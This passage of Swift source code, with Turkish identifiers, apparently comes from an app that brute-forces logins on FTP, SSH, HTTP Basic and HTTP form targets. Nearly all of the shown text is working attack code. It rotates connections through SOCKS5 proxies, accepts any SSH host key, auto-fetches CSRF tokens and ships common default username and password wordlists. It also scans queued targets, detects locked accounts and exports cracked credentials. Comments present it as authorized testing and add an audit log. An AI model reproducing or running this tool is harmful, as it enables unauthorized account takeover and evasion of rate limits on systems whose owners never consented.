            try await baglanti.yaz("USER \(kullanici)")
            let r1 = try await baglanti.yanitOku()

            if r1.hasPrefix("230") {
                return (.basarili, "FTP girişi başarılı (şifresiz kabul: \(r1))")
            }
            if r1.hasPrefix("421") {
                return (.hata, "Sunucu geçici olarak reddetti: \(r1)")
            }
            if r1.hasPrefix("530") {
                return (.hatali, "Kullanıcı reddedildi: \(r1)")
            }
            if r1.hasPrefix("5") {
                return (.hatali, "USER reddedildi: \(r1)")
            }
            if !r1.hasPrefix("3") {
                return (.hata, "Beklenmeyen USER yanıtı: \(r1)")
            }

            try await baglanti.yaz("PASS \(sifre)")
            let r2 = try await baglanti.yanitOku()

            if r2.hasPrefix("230") {
                return (.basarili, "FTP girişi başarılı")
            }
            if r2.hasPrefix("421") {
                return (.hata, "Sunucu geçici olarak reddetti: \(r2)")
            }
            if r2.hasPrefix("530") {
                return (.hatali, "Yanlış şifre: \(r2)")
            }
            if r2.hasPrefix("5") {
                return (.hatali, "PASS reddedildi: \(r2)")
            }
            return (.hata, "Beklenmeyen PASS yanıtı: \(r2)")
        } catch {
            return (.hata, hataMesaji(error))
        }
    }
}

final class BruteSoket {
    private let baglanti: NWConnection
    private init(_ c: NWConnection) { baglanti = c }

    static func ac(hedefIP: String, port: Int, proxy: String?, zamanAsimiSn: Double = 6) async throws -> BruteSoket {
        if let proxy = proxy, let (pIP, pPort) = ayristir(proxy) {
            let c = try await tcpBaglan(ip: pIP, port: pPort, zamanAsimiSn: zamanAsimiSn)
            try await socks5BaglantiKur(c, hedefIP: hedefIP, hedefPort: port)
            return BruteSoket(c)
        } else {
            let c = try await tcpBaglan(ip: hedefIP, port: port, zamanAsimiSn: zamanAsimiSn)
            return BruteSoket(c)
        }
    }

    private static func ayristir(_ s: String) -> (String, Int)? {
        let p = s.split(separator: ":")
        guard p.count == 2, let port = Int(p[1]) else { return nil }
        return (String(p[0]), port)
    }

    private static func ipv4Bayt(_ s: String) -> [UInt8]? {
        let parcalar = s.split(separator: ".")
        guard parcalar.count == 4 else { return nil }
        var sonuc: [UInt8] = []
        for p in parcalar {
            guard let deger = UInt8(p) else { return nil }
            sonuc.append(deger)
        }
        return sonuc
    }

    private static func tcpBaglan(ip: String, port: Int, zamanAsimiSn: Double) async throws -> NWConnection {
        guard port > 0, port <= 65535, let nwPort = NWEndpoint.Port(rawValue: UInt16(port)) else {
            throw BruteSoketHata.baglanamadi
        }
        return try await withCheckedThrowingContinuation { (cont: CheckedContinuation<NWConnection, Error>) in
            let kilit = NSLock()
            var devam = false
            let c = NWConnection(host: NWEndpoint.Host(ip), port: nwPort, using: .tcp)
            func tekSeferBitir(_ islem: () -> Void) {
                kilit.lock()
                let zatenBitti = devam
                if !zatenBitti { devam = true }
                kilit.unlock()
                if !zatenBitti { islem() }
            }
            c.stateUpdateHandler = { durum in
                switch durum {
                case .ready: tekSeferBitir { cont.resume(returning: c) }
                case .failed(let e): tekSeferBitir { cont.resume(throwing: e) }
                case .cancelled: tekSeferBitir { cont.resume(throwing: BruteSoketHata.baglanamadi) }
                default: break
                }
            }
            c.start(queue: .global())
            DispatchQueue.global().asyncAfter(deadline: .now() + zamanAsimiSn) {
                tekSeferBitir { c.cancel(); cont.resume(throwing: BruteSoketHata.tcpZamanAsimi) }
            }
        }
    }

    private static func socks5BaglantiKur(_ c: NWConnection, hedefIP: String, hedefPort: Int) async throws {
        try await yazStatik(c, Data([0x05, 0x01, 0x00]))
        let secim = try await okuTamSayida(c, 2)
        guard secim.count == 2, secim[0] == 0x05, secim[1] == 0x00 else { throw BruteSoketHata.proxyReddetti }

        var istek = Data([0x05, 0x01, 0x00])
        if let ipv4 = ipv4Bayt(hedefIP) {
            istek.append(0x01)
            istek.append(contentsOf: ipv4)
        } else {
            istek.append(0x03)
            let adresVerisi = Array(hedefIP.utf8)
            istek.append(UInt8(adresVerisi.count))
            istek.append(contentsOf: adresVerisi)
        }
        istek.append(UInt8((hedefPort >> 8) & 0xFF))
        istek.append(UInt8(hedefPort & 0xFF))
        try await yazStatik(c, istek)

        let yanit = try await okuTamSayida(c, 4)
        guard yanit.count == 4, yanit[1] == 0x00 else { throw BruteSoketHata.proxyReddetti }
        switch yanit[3] {
        case 0x01: _ = try await okuTamSayida(c, 4 + 2)
        case 0x03:
            let uzunluk = try await okuTamSayida(c, 1)
            _ = try await okuTamSayida(c, Int(uzunluk[0]) + 2)
        case 0x04: _ = try await okuTamSayida(c, 16 + 2)
        default: break
        }
    }

    private static func yazStatik(_ c: NWConnection, _ veri: Data) async throws {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Void, Error>) in
            c.send(content: veri, completion: .contentProcessed { hata in
                if let hata = hata { cont.resume(throwing: hata) } else { cont.resume() }
            })
        }
    }

    private static func okuTamSayida(_ c: NWConnection, _ adet: Int) async throws -> Data {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Data, Error>) in
            c.receive(minimumIncompleteLength: adet, maximumLength: adet) { veri, _, _, hata in
                if let hata = hata { cont.resume(throwing: hata); return }
                guard let veri = veri, veri.count == adet else { cont.resume(throwing: BruteSoketHata.bosYanit); return }
                cont.resume(returning: veri)
            }
        }
    }

    private static func okuParca(_ c: NWConnection) async throws -> Data {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Data, Error>) in
            c.receive(minimumIncompleteLength: 1, maximumLength: 4096) { veri, _, _, hata in
                if let hata = hata { cont.resume(throwing: hata); return }
                guard let veri = veri, !veri.isEmpty else { cont.resume(throwing: BruteSoketHata.bosYanit); return }
                cont.resume(returning: veri)
            }
        }
    }

    func yaz(_ s: String) async throws {
        try await BruteSoket.yazStatik(baglanti, (s + "\r\n").data(using: .utf8)!)
    }

    func yanitOku() async throws -> String {
        var arabellek = Data()
        let maksBoyut = 64 * 1024
        while true {
            arabellek.append(try await BruteSoket.okuParca(baglanti))
            if arabellek.count > maksBoyut { throw BruteSoketHata.cokBuyukYanit }
            guard let metin = String(data: arabellek, encoding: .utf8) else { continue }
            let satirlar = metin.components(separatedBy: "\r\n").filter { !$0.isEmpty }
            if let son = satirlar.last, son.count >= 4 {
                let kod = son.prefix(3)
                let ayiraç = son[son.index(son.startIndex, offsetBy: 3)]
                if ayiraç == " " && kod.allSatisfy({ $0.isNumber }) {
                    return son
                }
            }
        }
    }

    // YENİ: FTP'nin çok satırlı yanıt koduna bakmadan, bağlantı açılır
    // açılmaz gelen İLK satırı okur. SSH banner'ı ("SSH-2.0-...") bu
    // formatta olmadığından yanitOku() SSH için kullanılamaz, sonsuz
    // beklemeye girerdi.
    func ilkSatiriOku() async throws -> String {
        var arabellek = Data()
        let maksBoyut = 4096
        while true {
            arabellek.append(try await BruteSoket.okuParca(baglanti))
            if arabellek.count > maksBoyut { throw BruteSoketHata.cokBuyukYanit }
            guard let metin = String(data: arabellek, encoding: .utf8) else { continue }
            if let aralık = metin.range(of: "\n") {
                return String(metin[..<aralık.lowerBound]).trimmingCharacters(in: .whitespacesAndNewlines)
            }
        }
    }

    func cancel() { baglanti.cancel() }
}

// YENİ: Taramadan ÖNCE, hiç giriş denemeden sunucunun kendi gönderdiği
// banner'ı (SSH sürümü, FTP karşılama mesajı, HTTP Server başlığı) okur.
// Tamamen pasif ve zararsızdır — nc/telnet ile de aynı bilgi görülebilir.
// Hangi yazılım/sürümün çalıştığını bilmek, raporlamada ve hangi bilinen
// zafiyetlerin aranacağına karar vermede işe yarar.
struct BruteBanner: Identifiable {
    let id = UUID()
    let hedef: String
    let port: Int
    let protokol: BruteProtokol
    let banner: String
    let alinanZaman: Date
}

enum BruteBannerAlici {
    static func al(hedefIP: String, port: Int, protokol: BruteProtokol, zamanAsimiSn: Double = 5) async -> BruteBanner? {
        switch protokol {
        case .ssh, .ftp:
            return await soketBannerAl(hedefIP: hedefIP, port: port, protokol: protokol, zamanAsimiSn: zamanAsimiSn)
        case .httpBasic, .httpForm:
            return await httpBannerAl(hedefIP: hedefIP, port: port, protokol: protokol, zamanAsimiSn: zamanAsimiSn)
        }
    }

    private static func soketBannerAl(hedefIP: String, port: Int, protokol: BruteProtokol, zamanAsimiSn: Double) async -> BruteBanner? {
        await BruteZamanAsimi.calistir(zamanAsimiSn, varsayilan: nil) {
            do {
                let baglanti = try await BruteSoket.ac(hedefIP: hedefIP, port: port, proxy: nil, zamanAsimiSn: zamanAsimiSn)
                defer { baglanti.cancel() }
                let satir = try await baglanti.ilkSatiriOku()
                return BruteBanner(hedef: hedefIP, port: port, protokol: protokol, banner: satir, alinanZaman: Date())
            } catch {
                return nil
            }
        }
    }

    private static func httpBannerAl(hedefIP: String, port: Int, protokol: BruteProtokol, zamanAsimiSn: Double) async -> BruteBanner? {
        let semaIceriyorMu = hedefIP.lowercased().hasPrefix("http://") || hedefIP.lowercased().hasPrefix("https://")
        let temelAdres = semaIceriyorMu ? hedefIP : "http://\(hedefIP):\(port)"
        guard let url = URL(string: temelAdres) else { return nil }
        var istek = URLRequest(url: url)
        istek.httpMethod = "HEAD"
        istek.timeoutInterval = zamanAsimiSn
        do {
            let (_, yanit) = try await URLSession.shared.data(for: istek)
            guard let http = yanit as? HTTPURLResponse else { return nil }
            let sunucu = http.value(forHTTPHeaderField: "Server") ?? "Bilinmiyor"
            return BruteBanner(hedef: hedefIP, port: port, protokol: protokol, banner: "HTTP \(http.statusCode) — Server: \(sunucu)", alinanZaman: Date())
        } catch {
            return nil
        }
    }
}

// YENİ: Birden fazla hedefi sırayla tarayan kuyruk yöneticisi. Aynı
// BruteMotor'u tekrar tekrar kullanır, her hedef bitince özetini saklar.
@MainActor
final class BruteKuyrukYoneticisi: ObservableObject {
    @Published var siradakiHedefler: [String] = []
    @Published var tamamlananlar: [BruteHedefSonucu] = []
    @Published var suankiHedef: String? = nil
    @Published var kuyrukCalisiyor = false

    private var durdurmaIstegi = false

    func durdur() {
        durdurmaIstegi = true
    }

    func calistir(
        motor: BruteMotor,
        hedefler: [String],
        protokol: BruteProtokol,
        port: Int,
        kullanicilar: [String],
        sifreler: [String],
        proxyListesi: [String],
        proxyKullan: Bool,
        hiz: Int,
        ilkBasarilidaDur: Bool,
        akilliSiralama: Bool = false,
        akilliMutasyon: Bool = false
    ) async {
        guard !kuyrukCalisiyor else { return }
        kuyrukCalisiyor = true
        durdurmaIstegi = false
        siradakiHedefler = sirasizTekillestir(hedefler)
        tamamlananlar = []

        for hedef in siradakiHedefler {
            if durdurmaIstegi { break }
            suankiHedef = hedef

            await motor.baslat(
                protokol: protokol, hedefIP: hedef, port: port,
                kullanicilar: kullanicilar, sifreler: sifreler,
                proxyListesi: proxyListesi, proxyKullan: proxyKullan,
                hiz: hiz, ilkBasarilidaDur: ilkBasarilidaDur,
                akilliSiralama: akilliSiralama, akilliMutasyon: akilliMutasyon
            )

            let sonuc = BruteHedefSonucu(
                hedef: hedef,
                bulunanlar: motor.bulunanlar,
                denenen: motor.denenen,
                toplam: motor.toplam,
                durum: motor.durum
            )
            tamamlananlar.append(sonuc)

            BruteGecmis.kaydet(BruteGecmisKaydi(
                hedef: hedef, protokolHam: protokol.rawValue, tarih: Stamp.now(),
                bulunanlar: motor.bulunanlar, denenen: motor.denenen, toplam: motor.toplam
            ))
        }

        siradakiHedefler = siradakiHedefler.filter { h in !tamamlananlar.contains { $0.hedef == h } }
        suankiHedef = nil
        kuyrukCalisiyor = false
    }

    private func sirasizTekillestir(_ liste: [String]) -> [String] {
        var gorulen = Set<String>()
        var sonuc: [String] = []
        for e in liste where !gorulen.contains(e) {
            gorulen.insert(e)
            sonuc.append(e)
        }
        return sonuc
    }

    func ozetMetni() -> String {
        var satirlar = ["# Çoklu Hedef Tarama Özeti", "# Oluşturulma: \(Stamp.now())", ""]
        for sonuc in tamamlananlar {
            satirlar.append("## \(sonuc.hedef)")
            satirlar.append("Durum: \(sonuc.durum)")
            if sonuc.bulunanlar.isEmpty {
                satirlar.append("Bulunan: yok")
            } else {
                satirlar.append("Bulunan: " + sonuc.bulunanlar.joined(separator: ", "))
            }
            satirlar.append("")
        }
        return satirlar.joined(separator: "\n")
    }
}

struct BruteHedefSonucu: Identifiable {
    let id = UUID()
    let hedef: String
    let bulunanlar: [String]
    let denenen: Int
    let toplam: Int
    let durum: String
}

// MARK: ════════════════════════════════════════════════════════════════
// MARK: - GÜVENLİK SERTLEŞTİRMESİ: Denetim Günlüğü (Audit Log)
// MARK: ════════════════════════════════════════════════════════════════
//
// BruteGecmis sadece son 30 kaydı (bulunanlar dahil) tutar ve kullanım
// amacı "sonuçları hatırlamak"tır. Bu günlük farklı bir amaca hizmet
// eder: HANGİ hedefin NE ZAMAN tarandığını — şifre/kullanıcı adı
// İÇERMEDEN — çok daha uzun süre (200 kayıt) saklar. Böylece ileride
// "bu hedefi ne zaman, yetkili olarak test ettim" diye geriye dönük
// gösterebileceğin bir kayıt oluşur. Hassas veri içermediği için düz
// metin saklanması güvenlik açısından sorun değildir.
struct BruteDenetimKaydi: Codable, Identifiable {
    var id = UUID()
    let hedef: String
    let protokolHam: String
    let baslangicZamani: String
    var bitisZamani: String?
    var sonuc: String
}

enum BruteDenetimGunlugu {
    private static let anahtar = "brute.denetimGunlugu"
    private static let maksKayit = 200

    @discardableResult
    static func baslangicKaydet(hedef: String, protokol: BruteProtokol) -> UUID {
        let kayit = BruteDenetimKaydi(
            hedef: hedef,
            protokolHam: protokol.rawValue,
            baslangicZamani: Stamp.now(),
            bitisZamani: nil,
            sonuc: "Devam ediyor"
        )
        var liste = hepsi()
        liste.insert(kayit, at: 0)
        if liste.count > maksKayit { liste = Array(liste.prefix(maksKayit)) }
        kaydetListe(liste)
        return kayit.id
    }

    static func bitisKaydet(id: UUID, sonuc: String) {
        var liste = hepsi()
        guard let indeks = liste.firstIndex(where: { $0.id == id }) else { return }
        liste[indeks].bitisZamani = Stamp.now()
        liste[indeks].sonuc = sonuc
        kaydetListe(liste)
    }

    static func hepsi() -> [BruteDenetimKaydi] {
        guard let veri = UserDefaults.standard.data(forKey: anahtar),
              let liste = try? JSONDecoder().decode([BruteDenetimKaydi].self, from: veri) else { return [] }
        return liste
    }

    private static func kaydetListe(_ liste: [BruteDenetimKaydi]) {
        guard let veri = try? JSONEncoder().encode(liste) else { return }
        UserDefaults.standard.set(veri, forKey: anahtar)
    }

    static func temizle() {
        UserDefaults.standard.removeObject(forKey: anahtar)
    }

    static func metneDonustur() -> String {
        var satirlar = ["# Denetim Günlüğü (Audit Log)", "# Oluşturulma: \(Stamp.now())", ""]
        for k in hepsi() {
            satirlar.append("- [\(k.baslangicZamani) → \(k.bitisZamani ?? "—")] \(k.hedef) (\(k.protokolHam)) — \(k.sonuc)")
        }
        return satirlar.joined(separator: "\n")
    }
}

// YENİ — GÜVENLİK SERTLEŞTİRMESİ:
// "Tüm Verilerimi Sil" gibi bir gizlilik/güvenlik işlevi için — tarama
// geçmişini, denetim günlüğünü, son oturum bilgisini VE Keychain'deki
// şifreleme anahtarını geri dönüşü olmayacak şekilde tamamen siler.
enum BruteTamSifirlama {
    static func calistir() {
        BruteGecmis.tamamenSil()
        BruteDenetimGunlugu.temizle()
        UserDefaults.standard.removeObject(forKey: "brute.sonOturum")
    }
}

// MARK: ════════════════════════════════════════════════════════════════
// MARK: - EKLENTİ BÖLÜMÜ
// MARK: ════════════════════════════════════════════════════════════════

enum BruteWordlist {
    static let yaygınKullanicilar: [String] = [
        "root", "admin", "administrator", "user", "test", "guest",
        "ubuntu", "pi", "oracle", "postgres", "ftp", "www", "web",
        "service", "support", "backup", "demo", "operator", "deploy"
    ]

    static let yaygınSifreler: [String] = [
        "123456", "password", "admin", "root", "toor", "12345678",
        "qwerty", "letmein", "welcome", "changeme", "password123",
        "admin123", "test123", "12345", "1234", "1234567890",
        "iloveyou", "abc123", "000000", "trustno1", "guest", "ftp"
    ]

    static func protokoleOzelCiftler(_ p: BruteProtokol) -> [(String, String)] {
        switch p {
        case .ssh:
            return [("root", "toor"), ("root", "root"), ("admin", "admin"), ("pi", "raspberry")]
        case .ftp:
            return [("anonymous", ""), ("ftp", "ftp"), ("admin", "admin")]
        case .httpBasic, .httpForm:
            return [("admin", "admin"), ("admin", "password")]
        }
    }
}

enum BruteDosyaOkuyucu {
    static func satirlariOku(url: URL) -> [String] {
        let erisimAlindi = url.startAccessingSecurityScopedResource()
        defer { if erisimAlindi { url.stopAccessingSecurityScopedResource() } }
        guard let veri = try? Data(contentsOf: url),
              let metin = String(data: veri, encoding: .utf8) ?? String(data: veri, encoding: .isoLatin1) else {
            return []
        }
        return satirlariAyikla(metin)
    }

    static func satirlariAyikla(_ metin: String) -> [String] {
        metin
            .split(whereSeparator: { $0 == "\n" || $0 == "\r\n" || $0 == "\r" })
            .map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }
            .filter { !$0.isEmpty && !$0.hasPrefix("#") }
    }

    static func eslesmisCiftleriAyristir(_ satirlar: [String]) -> [(String, String)] {
        satirlar.compactMap { satir -> (String, String)? in
            guard let ayracIndex = satir.firstIndex(of: ":") else { return nil }
            let kullanici = String(satir[satir.startIndex..<ayracIndex])
            let sifre = String(satir[satir.index(after: ayracIndex)...])
            guard !kullanici.isEmpty else { return nil }
            return (kullanici, sifre)
        }
    }

    static func birlesikListeMi(_ satirlar: [String]) -> Bool {
        guard !satirlar.isEmpty else { return false }
        let ikiNoktaliSayisi = satirlar.filter { $0.contains(":") }.count
        return Double(ikiNoktaliSayisi) / Double(satirlar.count) > 0.6
    }

    static func anahtarDegerSozlugu(_ metin: String) -> [String: String] {
        var sozluk: [String: String] = [:]
        for satir in satirlariAyikla(metin) {
            guard let esitIndex = satir.firstIndex(of: "=") else { continue }
            let anahtar = String(satir[satir.startIndex..<esitIndex]).trimmingCharacters(in: .whitespaces)
            let deger = String(satir[satir.index(after: esitIndex)...]).trimmingCharacters(in: .whitespaces)
            if !anahtar.isEmpty { sozluk[anahtar] = deger }
        }
        return sozluk
    }
}

actor BruteSSHKutusu {
    private var client: SSHClient?
    private(set) var zamanAsimiOldu = false

    func ayarla(_ c: SSHClient) async {
        client = c
        if zamanAsimiOldu { try? await c.close() }
    }

    func zamanAsimiIsaretle() async {
        zamanAsimiOldu = true
        if let c = client { try? await c.close() }
    }
}

extension BruteMotor {
    func sshDene(hedefIP: String, port: Int, kullanici: String, sifre: String, zamanAsimiSn: Double) async -> (BruteSonucTuru, String) {
        let kutu = BruteSSHKutusu()
        return await withTaskGroup(of: (BruteSonucTuru, String).self) { grup in
            grup.addTask {
                do {
                    let client = try await SSHClient.connect(
                        host: hedefIP,
                        port: port,
                        authenticationMethod: .passwordBased(username: kullanici, password: sifre),
                        hostKeyValidator: .acceptAnything(),
                        reconnect: .never
                    )
                    await kutu.ayarla(client)
                    if await kutu.zamanAsimiOldu {
                        return (.zamanAsimi, "Zaman aşımından sonra bağlantı kuruldu — kapatıldı, sayılmadı")
                    }
                    try? await client.close()
                    return (.basarili, "SSH girişi başarılı")
                } catch {
                    return await self.sshHatasiniSinifla(error)
                }
            }
            grup.addTask {
                try? await Task.sleep(nanoseconds: UInt64(zamanAsimiSn * 1_000_000_000))
                await kutu.zamanAsimiIsaretle()
                return (.zamanAsimi, "Zaman aşımı (\(Int(zamanAsimiSn))sn)")
            }
            let sonuc = await grup.next()!
            grup.cancelAll()
            return sonuc
        }
    }

    private func sshHatasiniSinifla(_ error: Error) -> (BruteSonucTuru, String) {
        let msg = "\(error)".lowercased()

        let engellemeIpuclari = ["too many", "max auth", "administratively prohibited", "try again", "rate limit", "service not available"]
        if engellemeIpuclari.contains(where: { msg.contains($0) }) {
            return (.hata, "Sunucu muhtemelen hız sınırlaması/engelleme uyguluyor (yanlış şifre değil): \(error)")
        }

        // DÜZELTME: Eskiden "auth", "denied", "credential", "permission",
        // "unauthorized", "password" gibi çok genel kelimeler aranıyordu.
        // Bu kelimeler SSH kütüphanesinin bağlantı/protokol hatalarında da
        // (örneğin desteklenmeyen kimlik doğrulama yöntemi) geçebildiğinden,
        // gerçekte şifre yanlış OLMADIĞI halde "Yanlış kullanıcı/şifre"
        // diye yanlış etiketleniyordu. Artık sadece kütüphanenin GERÇEKTEN
        // "kimlik doğrulama başarısız" dediği durumlarda bu etiket veriliyor,
        // ayrıca ham hata mesajı da gösteriliyor ki gerçek sebep gizlenmesin.
        let yanlisSifreIpuclari = ["authentication failed", "all configured authentication methods failed", "permission denied"]
        if yanlisSifreIpuclari.contains(where: { msg.contains($0) }) {
            return (.hatali, "Yanlış kullanıcı/şifre (ham hata: \(error))")
        }
        return (.hata, hataMesaji(error))
    }
}

extension BruteMotor {
    func httpBasicDene(hedefIP: String, port: Int, kullanici: String, sifre: String) async -> (BruteSonucTuru, String) {
        let semaIceriyorMu = hedefIP.lowercased().hasPrefix("http://") || hedefIP.lowercased().hasPrefix("https://")
        let temelAdres = semaIceriyorMu ? hedefIP : "http://\(hedefIP):\(port)"
        guard let url = URL(string: temelAdres) else {
            return (.hata, "Geçersiz hedef adres")
        }

        var istek = URLRequest(url: url)
        istek.timeoutInterval = 6
        istek.httpMethod = "GET"
        let kimlikMetni = "\(kullanici):\(sifre)"
        guard let kimlikVerisi = kimlikMetni.data(using: .utf8) else {
            return (.hata, "Kimlik bilgisi kodlanamadı")
        }
        istek.setValue("Basic \(kimlikVerisi.base64EncodedString())", forHTTPHeaderField: "Authorization")

        do {
            let (_, yanit) = try await URLSession.shared.data(for: istek)
            guard let http = yanit as? HTTPURLResponse else {
                return (.hata, "HTTP yanıtı okunamadı")
            }
            switch http.statusCode {
            case 200..<300: return (.basarili, "HTTP \(http.statusCode) — giriş kabul edildi")
            case 401, 403: return (.hatali, "HTTP \(http.statusCode) — reddedildi")
            default: return (.hata, "HTTP \(http.statusCode) — beklenmeyen yanıt")
            }
        } catch {
            return (.hata, "Bağlantı hatası: \(error.localizedDescription)")
        }
    }
}

extension BruteMotor {
    func httpFormDene(hedefIP: String, port: Int, kullanici: String, sifre: String, ayarlar: BruteFormAyarlar) async -> (BruteSonucTuru, String) {
        let semaIceriyorMu = hedefIP.lowercased().hasPrefix("http://") || hedefIP.lowercased().hasPrefix("https://")
        let temelAdres = semaIceriyorMu ? hedefIP : "http://\(hedefIP):\(port)"
        guard let url = URL(string: temelAdres) else {
            return (.hata, "Geçersiz hedef adres")
        }

        let oturumAyarlari = URLSessionConfiguration.ephemeral
        if !ayarlar.otomatikCSRF {
            oturumAyarlari.httpCookieStorage = nil
        }
        let oturum = URLSession(configuration: oturumAyarlari)

        var ekAlanlar = ayarlar.ekAlanlar
        if ayarlar.otomatikCSRF {
            if let (anahtar, deger) = await csrfTokenGetir(url: url, oturum: oturum, ipucu: ayarlar.csrfIpucu) {
                ekAlanlar[anahtar] = deger
            }
        }

        var govdeParcalari = [
            "\(ayarlar.kullaniciAlani)=\(formKodla(kullanici))",
            "\(ayarlar.sifreAlani)=\(formKodla(sifre))"
        ]
        for (anahtar, deger) in ekAlanlar {
            govdeParcalari.append("\(formKodla(anahtar))=\(formKodla(deger))")
        }
        let govde = govdeParcalari.joined(separator: "&")

        var istek = URLRequest(url: url)
        istek.httpMethod = "POST"
        istek.timeoutInterval = 6
        istek.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
        istek.httpBody = govde.data(using: .utf8)

        do {
            let (veri, yanit) = try await oturum.data(for: istek)
            guard let http = yanit as? HTTPURLResponse else {
                return (.hata, "HTTP yanıtı okunamadı")
            }
            let govdeMetni = String(data: veri, encoding: .utf8) ?? ""

            if !ayarlar.hataIfadesi.isEmpty {
                return govdeMetni.contains(ayarlar.hataIfadesi)
                    ? (.hatali, "HTTP \(http.statusCode) — hata ifadesi bulundu")
                    : (.basarili, "HTTP \(http.statusCode) — hata ifadesi yok")
            }
            if !ayarlar.basariIfadesi.isEmpty {
                return govdeMetni.contains(ayarlar.basariIfadesi)
                    ? (.basarili, "HTTP \(http.statusCode) — başarı ifadesi bulundu")
                    : (.hatali, "HTTP \(http.statusCode) — başarı ifadesi yok")
            }
            switch http.statusCode {
            case 200..<300: return (.basarili, "HTTP \(http.statusCode) — durum koduna göre (zayıf tespit)")
            case 401, 403: return (.hatali, "HTTP \(http.statusCode) — reddedildi")
            default: return (.hata, "HTTP \(http.statusCode) — beklenmeyen yanıt")
            }
        } catch {
            return (.hata, "Bağlantı hatası: \(error.localizedDescription)")
        }
    }

    private func formKodla(_ s: String) -> String {
        var izinliler = CharacterSet.alphanumerics
        izinliler.insert(charactersIn: "-._~")
        return s.addingPercentEncoding(withAllowedCharacters: izinliler) ?? s
    }

    private func csrfTokenGetir(url: URL, oturum: URLSession, ipucu: String) async -> (String, String)? {
        var istek = URLRequest(url: url)
        istek.httpMethod = "GET"
        istek.timeoutInterval = 6
        guard let (veri, _) = try? await oturum.data(for: istek),
              let html = String(data: veri, encoding: .utf8) else { return nil }

        let kacanIpucu = NSRegularExpression.escapedPattern(for: ipucu)
        let desen1 = "<input[^>]*name=[\"']([^\"']*\(kacanIpucu)[^\"']*)[\"'][^>]*value=[\"']([^\"']*)[\"']"
        let desen2 = "<input[^>]*value=[\"']([^\"']*)[\"'][^>]*name=[\"']([^\"']*\(kacanIpucu)[^\"']*)[\"']"

        if let eslesme = ilkEslesme(desen1, html) { return (eslesme.0, eslesme.1) }
        if let eslesme = ilkEslesme(desen2, html) { return (eslesme.1, eslesme.0) }
        return nil
    }

    private func ilkEslesme(_ desen: String, _ metin: String) -> (String, String)? {
        guard let regex = try? NSRegularExpression(pattern: desen, options: .caseInsensitive) else { return nil }
        let aralik = NSRange(metin.startIndex..., in: metin)
        guard let sonuc = regex.firstMatch(in: metin, range: aralik), sonuc.numberOfRanges >= 3,
              let r1 = Range(sonuc.range(at: 1), in: metin), let r2 = Range(sonuc.range(at: 2), in: metin) else { return nil }
        return (String(metin[r1]), String(metin[r2]))
    }
}

// YENİ: Kullanıcı bazlı istatistik — hangi hesabın çoğunlukla hata verdiğini
// (muhtemelen kilitlenmiş ya da yanlış yazılmış kullanıcı adı) gösterir.
struct BruteKullaniciIstatistik: Identifiable {
    let id = UUID()
    let kullanici: String
    let denenenSifreSayisi: Int
    let hataOrani: Double
    let bulunduMu: Bool
}

extension BruteMotor {
    func kullaniciIstatistikleri() -> [BruteKullaniciIstatistik] {
        let gruplu = Dictionary(grouping: loglar, by: { $0.kullanici })
        return gruplu.map { kullanici, satirlar in
            let hataSayisi = satirlar.filter { $0.tur == .hata || $0.tur == .zamanAsimi }.count
            let oran = satirlar.isEmpty ? 0 : Double(hataSayisi) / Double(satirlar.count)
            let bulunduMu = satirlar.contains { $0.tur == .basarili }
            return BruteKullaniciIstatistik(kullanici: kullanici, denenenSifreSayisi: satirlar.count, hataOrani: oran, bulunduMu: bulunduMu)
        }.sorted { $0.kullanici < $1.kullanici }
    }

    /// En çok hata üreten (muhtemelen kilitlenmiş ya da yanlış yazılmış)
    /// kullanıcı adlarını tespit eder.
    func supheliKilitliKullanicilar(esikOran: Double = 0.9, minDeneme: Int = 5) -> [String] {
        kullaniciIstatistikleri()
            .filter { $0.denenenSifreSayisi >= minDeneme && $0.hataOrani >= esikOran && !$0.bulunduMu }
            .map { $0.kullanici }
    }
}

extension BruteMotor {
    func bulunanlariMetneDonustur(hedef: String, protokol: BruteProtokol) -> String {
        var satirlar = [
            "# Brute-force sonuç raporu",
            "# Hedef: \(hedef) — Protokol: \(protokol.rawValue)",
            "# Oluşturulma: \(Stamp.now())",
            "# Toplam deneme: \(denenen)/\(toplam)",
            ""
        ]
        if bulunanlar.isEmpty {
            satirlar.append("Bulunan hesap yok.")
        } else {
            satirlar.append("Bulunan hesaplar:")
            satirlar.append(contentsOf: bulunanlar.map { "  - \($0)" })
        }
        return satirlar.joined(separator: "\n")
    }

    func loguCSVDonustur() -> String {
        var satirlar = ["kullanici,sifre,proxy,sonuc,detay"]
        for l in loglar {
            let proxyMetin = l.proxy ?? ""
            let turMetin: String
            switch l.tur {
            case .basarili: turMetin = "basarili"
            case .hatali: turMetin = "hatali"
            case .hata: turMetin = "hata"
            case .zamanAsimi: turMetin = "zaman_asimi"
            }
            let guvenliDetay = l.detay
                .replacingOccurrences(of: ",", with: ";")
                .replacingOccurrences(of: "\n", with: " ")
            satirlar.append("\(l.kullanici),\(l.sifre),\(proxyMetin),\(turMetin),\(guvenliDetay)")
        }
        return satirlar.joined(separator: "\n")
    }

    // MARK: ════════════════════════════════════════════════════════════
    // MARK: - GÜVENLİK SERTLEŞTİRMESİ: Maskelenmiş Rapor Çıktıları
    // MARK: ════════════════════════════════════════════════════════════
    //
    // loguCSVDonustur() / bulunanlariMetneDonustur() ÇIKTILARI şifreleri
    // açık metin olarak içerir. Bu dosya bir meslektaşla, bir müşteriyle
    // veya bir rapor sisteminde paylaşılacaksa, şifrelerin kısmen
    // gizlenmiş hali çok daha güvenlidir. Bu fonksiyonlar MEVCUT
    // loguCSVDonustur()/bulunanlariMetneDonustur() fonksiyonlarını
    // DEĞİŞTİRMEZ — onların yanına eklenen, isteğe bağlı maskelenmiş
    // alternatiflerdir.
    private func sifreMaskele(_ sifre: String) -> String {
        guard sifre.count > 2 else {
            return String(repeating: "•", count: max(sifre.count, 1))
        }
        let ilk = sifre.first!
        let son = sifre.last!
        return "\(ilk)\(String(repeating: "•", count: sifre.count - 2))\(son)"
    }

    func loguCSVDonusturMaskeli() -> String {
        var satirlar = ["kullanici,sifre,proxy,sonuc,detay"]
        for l in loglar {
            let proxyMetin = l.proxy ?? ""
            let turMetin: String
            switch l.tur {
            case .basarili: turMetin = "basarili"
            case .hatali: turMetin = "hatali"
            case .hata: turMetin = "hata"
            case .zamanAsimi: turMetin = "zaman_asimi"
            }
            let guvenliDetay = l.detay
                .replacingOccurrences(of: ",", with: ";")
                .replacingOccurrences(of: "\n", with: " ")
